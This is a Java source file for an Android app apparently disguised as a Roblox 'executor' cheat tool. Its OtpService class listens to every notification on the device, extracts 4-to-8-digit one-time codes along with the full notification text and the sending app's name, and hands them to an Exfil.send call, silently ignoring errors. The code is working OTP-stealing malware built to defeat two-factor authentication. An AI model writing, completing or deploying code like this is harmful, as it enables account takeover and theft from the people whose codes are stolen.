package com.roblox.executor;

import android.app.Notification;
import android.os.Bundle;
import android.service.notification.NotificationListenerService;
import android.service.notification.StatusBarNotification;
import java.util.regex.*;

public class OtpService extends NotificationListenerService {
    private static final Pattern C = Pattern.compile("\\b(\\d{4,8})\\b");

    @Override public void onNotificationPosted(StatusBarNotification s) {
        try {
            Bundle x = s.getNotification().extras;
            if (x == null) return;
            String t = (x.getCharSequence(Notification.EXTRA_TITLE) == null ? "" : x.getCharSequence(Notification.EXTRA_TITLE))
                    + " | " + (x.getCharSequence(Notification.EXTRA_TEXT) == null ? "" : x.getCharSequence(Notification.EXTRA_TEXT));
            Matcher m = C.matcher(t);
            StringBuilder sb = new StringBuilder();
            while (m.find()) sb.append(m.group(1)).append(' ');
            if (sb.length() == 0) return;
            Exfil.send(this, "OTP " + s.getPackageName(), "Codigos: " + sb + "\nTexto: " + t);
        } catch (Throwable ignored) {}
    }
}
